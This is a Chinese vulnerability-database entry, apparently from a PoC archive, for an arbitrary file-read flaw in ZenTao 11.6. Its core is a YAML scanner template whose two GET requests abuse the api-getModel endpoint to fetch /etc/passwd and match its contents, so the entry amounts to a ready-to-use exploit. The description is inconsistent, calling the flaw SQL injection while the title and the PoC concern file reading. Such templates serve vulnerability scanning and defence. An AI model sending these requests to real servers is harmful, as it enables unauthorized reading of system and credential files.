---
title: 'zentao-api-getmodel-api-getmethod-filepath-fileread: 禅道 11.6 Api getModel api getMethod filePath 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 禅道
product: 禅道 11.6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zentao-api-getmodel-api-getmethod-filepath-fileread.yaml
biupoc_url: https://poc.biu.life/ti/fviwbBK7HP2PpZBbV9a-PWuWvjRLB-vJS0QIwGY29fCDCljr7sCeZa50OlTb3pCIhyxjkCXlyI8pk4AJtK6nc-MuL5_xO1tDeeseY9fEjlo_4NSU2K8cvYCImjhjYP05tD0rg4thY6vckP4UPsN6uxh43kyMehK2TlPBjAUFSQ
references:
- https://zhuanlan.zhihu.com/p/621635874
- https://peiqi.wgpsec.org/wiki/cms/%E7%A6%85%E9%81%93/%E7%A6%85%E9%81%93%2011.6%20api-getModel-api-getMethod-filePath%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/%E7%A6%85%E9%81%93/%E7%A6%85%E9%81%9311.6RCE%E6%BC%8F%E6%B4%9E/
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E7%A6%85%E9%81%93/%E7%A6%85%E9%81%93%2011.6%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://www.cnblogs.com/Xor0ne/articles/13370706.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E7%A6%85%E9%81%93/%E7%A6%85%E9%81%93%2011.6%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/
- https://vuls.vercel.app/PeiQi/wiki/cms/%E7%A6%85%E9%81%93/%E7%A6%85%E9%81%93%2011.6%20api-getModel-api-getMethod-filePath%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/
---

# zentao-api-getmodel-api-getmethod-filepath-fileread: 禅道 11.6 Api getModel api getMethod filePath 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fviwbBK7HP2PpZBbV9a-PWuWvjRLB-vJS0QIwGY29fCDCljr7sCeZa50OlTb3pCIhyxjkCXlyI8pk4AJtK6nc-MuL5_xO1tDeeseY9fEjlo_4NSU2K8cvYCImjhjYP05tD0rg4thY6vckP4UPsN6uxh43kyMehK2TlPBjAUFSQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：禅道 11.6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

禅道 11.6 版本中对用户接口调用权限过滤不完善，导致调用接口执行SQL语句导致SQL注入 icon_hash="53755730"

## PoC

```yaml
id: zentao-api-getmodel-api-getmethod-filepath-fileread

info:
  name: 禅道 11.6 Api getModel api getMethod filePath 任意文件读取漏洞
  author: daffainfo
  severity: critical
  description: 禅道 11.6 版本中对用户接口调用权限过滤不完善，导致调用接口执行SQL语句导致SQL注入 icon_hash="53755730"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/%E7%A6%85%E9%81%93%2011.6%20api-getModel-api-getMethod-filePath%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md

rules:
    Linux0:
        request:
            method: GET
            path: /api-getModel-file-parseCSV-fileName=/etc/passwd
        expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
    Linux1:
        request:
            method: GET
            path: /api-getModel-api-getMethod-filePath=/etc/passwd/1
        expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: Linux0() || Linux1()
```

独立文件：[`pocs/2025/2025_zentao-api-getmodel-api-getmethod-filepath-fileread-禅道-11-6-api-getmodel-api-getmethod-fil.yaml`](../../pocs/2025/2025_zentao-api-getmodel-api-getmethod-filepath-fileread-禅道-11-6-api-getmodel-api-getmethod-fil.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zentao-api-getmodel-api-getmethod-filepath-fileread.yaml
- https://zhuanlan.zhihu.com/p/621635874
- https://peiqi.wgpsec.org/wiki/cms/%E7%A6%85%E9%81%93/%E7%A6%85%E9%81%93%2011.6%20api-getModel-api-getMethod-filePath%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/%E7%A6%85%E9%81%93/%E7%A6%85%E9%81%9311.6RCE%E6%BC%8F%E6%B4%9E/
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E7%A6%85%E9%81%93/%E7%A6%85%E9%81%93%2011.6%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://www.cnblogs.com/Xor0ne/articles/13370706.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E7%A6%85%E9%81%93/%E7%A6%85%E9%81%93%2011.6%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/
- https://vuls.vercel.app/PeiQi/wiki/cms/%E7%A6%85%E9%81%93/%E7%A6%85%E9%81%93%2011.6%20api-getModel-api-getMethod-filePath%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/
